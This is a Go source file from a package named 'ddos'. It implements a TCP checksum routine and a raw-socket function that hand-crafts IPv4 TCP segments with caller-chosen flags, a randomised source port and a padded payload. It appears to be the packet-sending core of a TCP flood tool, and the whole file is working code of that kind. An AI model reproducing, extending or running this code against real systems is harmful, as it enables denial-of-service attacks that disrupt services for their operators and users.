package ddos

import (
	"context"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"time"
)

func tcpChecksum(src, dst net.IP, seg []byte) uint16 {
	var sum uint32
	add := func(b []byte) {
		for i := 0; i+1 < len(b); i += 2 {
			sum += uint32(binary.BigEndian.Uint16(b[i : i+2]))
		}
		if len(b)%2 == 1 {
			sum += uint32(b[len(b)-1]) << 8
		}
	}
	add(src.To4())
	add(dst.To4())
	sum += 6
	sum += uint32(len(seg))
	add(seg)
	for (sum >> 16) != 0 {
		sum = (sum & 0xffff) + (sum >> 16)
	}
	return ^uint16(sum)
}

// sendRawTCP sends one IPv4 TCP segment through an ip4:tcp raw socket (kernel
// supplies the IP header). Requires root/CAP_NET_RAW; callers gate by caps.
func sendRawTCP(ctx context.Context, target string, flags byte, payloadSize int) error {
	host, portStr, err := net.SplitHostPort(target)
	if err != nil {
		return err
	}
	dst := net.ParseIP(host).To4()
	if dst == nil {
		return fmt.Errorf("tcp raw requires IPv4 target")
	}
	var port int
	fmt.Sscanf(portStr, "%d", &port)
	if port < 1 || port > 65535 {
		return fmt.Errorf("bad port")
	}
	pc, err := net.Dial("udp", target)
	if err != nil {
		return err
	}
	src := pc.LocalAddr().(*net.UDPAddr).IP.To4()
	pc.Close()
	if src == nil {
		return fmt.Errorf("no local IPv4")
	}
	conn, err := net.ListenPacket("ip4:tcp", "0.0.0.0")
	if err != nil {
		return err
	}
	defer conn.Close()
	if dl, ok := ctx.Deadline(); ok {
		_ = conn.SetDeadline(dl)
	}
	sz := payloadSize
	if sz < 0 {
		sz = 0
	}
	if sz > 1400 {
		sz = 1400
	}
	var rb [2]byte
	_, _ = rand.Read(rb[:])
	seg := make([]byte, 20+sz)
	binary.BigEndian.PutUint16(seg[0:2], uint16(1024+int(rb[0])*8))
	binary.BigEndian.PutUint16(seg[2:4], uint16(port))
	binary.BigEndian.PutUint32(seg[4:8], uint32(time.Now().UnixNano()))
	seg[12] = 5 << 4
	seg[13] = flags
	binary.BigEndian.PutUint16(seg[14:16], 65535)
	cs := tcpChecksum(src, dst, seg)
	binary.BigEndian.PutUint16(seg[16:18], cs)
	_, err = conn.WriteTo(seg, &net.IPAddr{IP: dst})
	return err
}
